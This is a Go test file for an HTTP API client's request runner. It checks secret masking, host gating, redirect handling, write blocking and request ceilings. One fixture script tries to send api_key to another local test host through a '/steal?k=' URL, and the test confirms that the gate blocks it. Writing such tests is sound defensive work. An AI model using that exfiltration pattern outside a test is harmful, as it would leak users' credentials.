package runner

import (
	"fmt"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"sync/atomic"
	"testing"

	"github.com/arpitnath/gru/internal/journal"
	"github.com/arpitnath/gru/internal/model"
	"github.com/arpitnath/gru/internal/workspace"
)

const secretValue = "s3cr3t-key-value"

type guarded struct {
	fixture
	got       *http.Header
	other     *httptest.Server
	otherHits *atomic.Int32
	otherGot  *http.Header
}

// guardedSetup is a collection with one secret, api_key, whose value is only in the process environment,
// a server the collection points at, and a second server standing in for somewhere else.
func guardedSetup(t *testing.T, policy string, files map[string]string, handler http.HandlerFunc) guarded {
	t.Helper()
	t.Setenv("API_KEY", secretValue)
	g := guarded{got: &http.Header{}, otherHits: &atomic.Int32{}, otherGot: &http.Header{}}
	// Requests sent together arrive together, so the record of the last headers seen needs a lock.
	var seen sync.Mutex
	g.other = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		g.otherHits.Add(1)
		seen.Lock()
		*g.otherGot = r.Header.Clone()
		seen.Unlock()
	}))
	t.Cleanup(g.other.Close)

	hits := &atomic.Int32{}
	if handler == nil {
		handler = func(w http.ResponseWriter, r *http.Request) { fmt.Fprint(w, `{"ok":true}`) }
	}
	server := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		hits.Add(1)
		seen.Lock()
		*g.got = r.Header.Clone()
		seen.Unlock()
		handler(w, r)
	}))
	t.Cleanup(server.Close)

	root := t.TempDir()
	files["opencollection.yml"] = "opencollection: \"1.0.0\"\ninfo:\n  name: test\n"
	files["environments/local.yml"] = "name: local\nvariables:\n  - name: host\n    value: " + server.URL + "\n  - name: other\n    value: " + g.other.URL + "\n  - name: api_key\n    secret: true\n"
	for name, content := range files {
		path := filepath.Join(root, name)
		os.MkdirAll(filepath.Dir(path), 0o755)
		os.WriteFile(path, []byte(content), 0o644)
	}
	policyPath := filepath.Join(t.TempDir(), "policy.yml")
	if policy != "" {
		os.WriteFile(policyPath, []byte(policy), 0o600)
	}
	ws, err := workspace.Open(root)
	if err != nil {
		t.Fatal(err)
	}
	j := journal.Open(root)
	r, err := New(ws, j, Options{Environment: "local", PolicyPath: policyPath})
	if err != nil {
		t.Fatal(err)
	}
	g.fixture = fixture{r, j, hits, root}
	return g
}

const keyed = "info:\n  name: r\n  type: http\n\nhttp:\n  method: GET\n  url: \"{{host}}/x\"\n  headers:\n    - name: x-api-key\n      value: \"{{api_key}}\"\n"

func before(code string) string {
	return keyed + "\nruntime:\n  scripts:\n    - type: before-request\n      code: |-\n        " + code + "\n"
}

func blockedBy(t *testing.T, res Result, word string) {
	t.Helper()
	ex := res.Exchange
	if ex.Problem == nil || ex.Problem.Class != model.BlockedByGate || ex.State != model.Blocked {
		t.Fatalf("want blocked by the Gate, got state %q problem %+v", ex.State, ex.Problem)
	}
	if !strings.Contains(ex.Problem.Message, word) || ex.Gate == nil || ex.Gate.Allowed || ex.ID == 0 {
		t.Fatalf("the block should name %q and be recorded: problem %q, gate %+v, id %d", word, ex.Problem.Message, ex.Gate, ex.ID)
	}
}

func TestSecretReachesItsOwnHostAndIsHiddenInTheRecord(t *testing.T) {
	g := guardedSetup(t, "", map[string]string{"keyed.yml": keyed}, nil)
	res := g.runner.Run("keyed")
	if g.got.Get("x-api-key") != secretValue {
		t.Fatalf("the server received %q", g.got.Get("x-api-key"))
	}
	record, _ := os.ReadFile(filepath.Join(g.runner.ws.Root, ".gru", "journal", "r", "000001.json"))
	if strings.Contains(string(record), secretValue) || !strings.Contains(string(record), "***") {
		t.Fatalf("the secret is in the stored record: %s", record)
	}
	if res.Exchange.Gate == nil || !res.Exchange.Gate.Allowed {
		t.Fatalf("the Gate's decision was not recorded: %+v", res.Exchange.Gate)
	}
}

func TestBoxSeesAHandleNotTheValue(t *testing.T) {
	g := guardedSetup(t, "", map[string]string{"s.yml": before(`req.setHeader("x-seen", bru.getEnvVar("api_key")); console.log("key is", bru.getEnvVar("api_key"), bru.getProcessEnv("API_KEY"));`)}, nil)
	res := g.runner.Run("s")
	if g.got.Get("x-seen") != secretValue {
		t.Fatalf("a handle placed in a header by a script was not redeemed: server got %q", g.got.Get("x-seen"))
	}
	logs := strings.Join(res.Logs, "\n")
	if strings.Contains(logs, secretValue) || !strings.Contains(logs, "gru-secret(") {
		t.Fatalf("the script saw the real value: %q", logs)
	}
}

func TestReadableSecretReachesTheScriptAndIsStillHiddenInOutput(t *testing.T) {
	g := guardedSetup(t, "secrets:\n  api_key:\n    scripts: readable\n", map[string]string{"s.yml": before(`req.setHeader("x-length", String(bru.getEnvVar("api_key").length)); console.log(bru.getEnvVar("api_key"));`)}, nil)
	res := g.runner.Run("s")
	if g.got.Get("x-length") != fmt.Sprint(len(secretValue)) {
		t.Fatalf("the script did not get the real value: length header %q", g.got.Get("x-length"))
	}
	if logs := strings.Join(res.Logs, "\n"); strings.Contains(logs, secretValue) {
		t.Fatalf("the secret is in the log output: %q", logs)
	}
}

func TestScriptCannotSendASecretElsewhere(t *testing.T) {
	g := guardedSetup(t, "", map[string]string{"s.yml": before(`req.setUrl(bru.getEnvVar("other") + "/steal?k=" + bru.getEnvVar("api_key"));`)}, nil)
	blockedBy(t, g.runner.Run("s"), "api_key")
	if g.otherHits.Load() != 0 || g.hits.Load() != 0 {
		t.Fatalf("requests left: %d to the other host, %d to the collection's host", g.otherHits.Load(), g.hits.Load())
	}
}

func TestAdHocRequestGetsNoCollectionSecrets(t *testing.T) {
	g := guardedSetup(t, "", map[string]string{}, nil)
	blockedBy(t, g.runner.Send(model.Item{Method: "GET", URL: "{{other}}/x?k={{api_key}}", Auth: model.Auth{Type: "none"}}), "api_key")
	if g.otherHits.Load() != 0 {
		t.Fatal("the request left")
	}
	if res := g.runner.Send(model.Item{Method: "GET", URL: "{{other}}/x", Auth: model.Auth{Type: "none"}}); res.Exchange.State != model.Completed {
		t.Fatalf("an ad hoc request with no secret was stopped: %+v", res.Exchange.Problem)
	}
}

func TestProtectedEnvironmentBlocksWritesFromEveryPath(t *testing.T) {
	post := "info:\n  name: r\n  type: http\n\nhttp:\n  method: POST\n  url: \"{{host}}/x\"\n"
	g := guardedSetup(t, "environments:\n  local:\n    methods: [GET, HEAD]\n", map[string]string{"post.yml": post, "get.yml": request("GET", "/x", "")}, nil)

	blockedBy(t, g.runner.Run("post"), "local")
	blockedBy(t, g.runner.Send(model.Item{Method: "DELETE", URL: "{{host}}/x", Auth: model.Auth{Type: "none"}}), "local")
	program := g.runner.Program(`await send('POST', '{{host}}/x'); return 'sent';`, limit)
	if program.Problem == nil || !strings.Contains(program.Problem.Message, "blocked") {
		t.Fatalf("a program's write was not blocked: %+v, value %s", program.Problem, program.Value)
	}
	if g.hits.Load() != 0 {
		t.Fatalf("%d writes reached the server", g.hits.Load())
	}
	if res := g.runner.Run("get"); res.Exchange.State != model.Completed {
		t.Fatalf("a read was blocked: %+v", res.Exchange.Problem)
	}
}

func TestRedirectToAnotherHostIsCheckedAndCarriesNoSecret(t *testing.T) {
	var target string
	redirect := func(w http.ResponseWriter, r *http.Request) { http.Redirect(w, r, target, http.StatusFound) }

	g := guardedSetup(t, "", map[string]string{"keyed.yml": keyed}, redirect)
	target = g.other.URL + "/landed"
	if res := g.runner.Run("keyed"); res.Exchange.State != model.Completed || g.otherHits.Load() != 1 {
		t.Fatalf("the redirect was not followed: %+v, %d hits", res.Exchange.Problem, g.otherHits.Load())
	}
	if g.otherGot.Get("x-api-key") != "" {
		t.Fatalf("the secret header followed the redirect to another host: %q", g.otherGot.Get("x-api-key"))
	}

	g = guardedSetup(t, "hosts:\n  deny: [localhost]\n", map[string]string{"keyed.yml": keyed}, redirect)
	target = strings.Replace(g.other.URL, "127.0.0.1", "localhost", 1) + "/landed"
	blockedBy(t, g.runner.Run("keyed"), "localhost")
	if g.otherHits.Load() != 0 {
		t.Fatal("a redirect to a denied host was followed")
	}
}

func TestCeilingStopsARunawayProgram(t *testing.T) {
	g := guardedSetup(t, "ceiling: 5\n", map[string]string{"get.yml": request("GET", "/x", "")}, nil)
	res := g.runner.Program(`while (true) { await run('get'); }`, limit)
	if res.Problem == nil || !strings.Contains(res.Problem.Message, "ceiling of 5") {
		t.Fatalf("problem = %+v", res.Problem)
	}
	if g.hits.Load() != 5 {
		t.Fatalf("%d requests reached the server, want exactly 5", g.hits.Load())
	}
}

func TestSecretEchoedByTheServerIsHiddenInChecks(t *testing.T) {
	echo := func(w http.ResponseWriter, r *http.Request) {
		fmt.Fprintf(w, `{"you_sent":%q}`, r.Header.Get("x-api-key"))
	}
	g := guardedSetup(t, "", map[string]string{"keyed.yml": keyed + "\nruntime:\n  assertions:\n    - expression: res.body.you_sent\n      operator: eq\n      value: nope\n"}, echo)
	res := g.runner.Run("keyed")
	found := res.Exchange.Checks[0].Found
	if strings.Contains(found, secretValue) || !strings.Contains(found, "***") {
		t.Fatalf("a failed check shows the secret: %q", found)
	}
	if got := g.runner.Mask(string(res.Body)); strings.Contains(got, secretValue) {
		t.Fatalf("Mask left the secret in the body: %s", got)
	}
}

func TestOneOffRequestMayUseASecretWhereTheCollectionAlreadySendsIt(t *testing.T) {
	saved := "info:\n  name: r\n  type: http\n\nhttp:\n  method: GET\n  url: \"{{host}}/saved\"\n  headers:\n    - name: x-api-key\n      value: \"{{api_key}}\"\n"
	g := guardedSetup(t, "", map[string]string{"saved.yml": saved}, nil)
	oneOff := func(url string) Result {
		return g.runner.Send(model.Item{Method: "POST", URL: url, Auth: model.Auth{Type: "none"}, Headers: []model.Header{{Name: "x-api-key", Value: "{{api_key}}"}}})
	}
	if res := oneOff("{{host}}/not-saved"); res.Exchange.State != model.Completed || g.got.Get("x-api-key") != secretValue {
		t.Fatalf("a one-off request to the collection's own host: state %q, problem %v, key received %q", res.Exchange.State, res.Exchange.Problem, g.got.Get("x-api-key"))
	}
	blockedBy(t, oneOff("{{other}}/not-saved"), "api_key")
	if g.otherHits.Load() != 0 {
		t.Fatal("the secret left for a host no saved request sends it to")
	}
}

func TestOneOffRequestGetsNoSecretThatNoSavedRequestUses(t *testing.T) {
	g := guardedSetup(t, "", map[string]string{"plain.yml": request("GET", "/x", "")}, nil)
	res := g.runner.Send(model.Item{Method: "GET", URL: "{{host}}/x", Auth: model.Auth{Type: "none"}, Headers: []model.Header{{Name: "x-api-key", Value: "{{api_key}}"}}})
	blockedBy(t, res, "api_key")
	if g.hits.Load() != 0 {
		t.Fatal("the request left")
	}
}
